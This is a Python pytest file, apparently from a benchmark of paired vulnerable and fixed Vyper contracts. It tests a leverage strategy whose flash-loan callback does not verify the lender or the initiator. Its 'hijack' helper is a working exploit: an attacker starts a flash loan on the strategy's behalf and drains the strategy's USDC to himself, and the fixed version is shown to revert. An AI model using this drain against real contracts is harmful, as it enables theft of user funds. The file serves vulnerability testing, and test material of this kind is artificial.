"""
Cặp composability/Leverage (.vy): callback onFlashLoan không kiểm tra lender và người khởi tạo.
Bối cảnh: chiến lược giữ quỹ 50.000 USDC; FlashLender (fixture `lender`) có 1.000.000 USDC, phí 0,09%.
Kịch bản: attacker tự gọi lender.flashLoan(receiver = chiến lược, data = (attacker, quỹ − phí)).
  Vuln : chiến lược chi gần hết quỹ cho attacker rồi tự trả phí khoản vay.
  Fixed: onFlashLoan revert "only self-initiated" (gọi qua lender) / "only lender" (gọi trực tiếp).
"""
import boa
import pytest
from eth_abi import encode

from tests.conftest import E18, load_dev

GROUP, EXT = "composability", ".vy"
FUND = 50_000 * E18
LOAN = 1_000 * E18


def setup_strategy(name, usdc, lender):
    s = load_dev(GROUP, name + EXT, usdc.address, lender.address)
    usdc.mint(s.address, FUND)
    return s


@pytest.fixture(params=["Vuln_Leverage", "Fixed_Leverage"])
def strategy(request, usdc, lender):
    return setup_strategy(request.param, usdc, lender)


def test_normal_usage(strategy, usdc, lender, alice):
    """owner chạy một vòng: vay 10.000, chi 100 cho alice, trả nợ + phí; người lạ không chạy được."""
    fee = lender.flashFee(10_000 * E18)
    strategy.run(10_000 * E18, alice, 100 * E18)
    assert usdc.balanceOf(alice) == 100 * E18
    assert usdc.balanceOf(strategy.address) == FUND - 100 * E18 - fee
    with boa.env.prank(alice), boa.reverts("only owner"):
        strategy.run(LOAN, alice, 1)


def hijack(strategy, usdc, lender, attacker):
    payout = usdc.balanceOf(strategy.address) - lender.flashFee(LOAN)
    with boa.env.prank(attacker):
        lender.flashLoan(strategy.address, LOAN, encode(["address", "uint256"], [attacker, payout]))


def test_exploit_vuln(usdc, lender, attacker):
    s = setup_strategy("Vuln_Leverage", usdc, lender)
    hijack(s, usdc, lender, attacker)
    assert usdc.balanceOf(attacker) == FUND - lender.flashFee(LOAN) and usdc.balanceOf(s.address) == 0


def test_exploit_fixed(usdc, lender, attacker):
    s = setup_strategy("Fixed_Leverage", usdc, lender)
    with boa.reverts("only self-initiated"):
        hijack(s, usdc, lender, attacker)
    with boa.env.prank(attacker), boa.reverts("only lender"):
        s.onFlashLoan(attacker, 0, 0, encode(["address", "uint256"], [attacker, FUND]))
    assert usdc.balanceOf(attacker) == 0 and usdc.balanceOf(s.address) == FUND
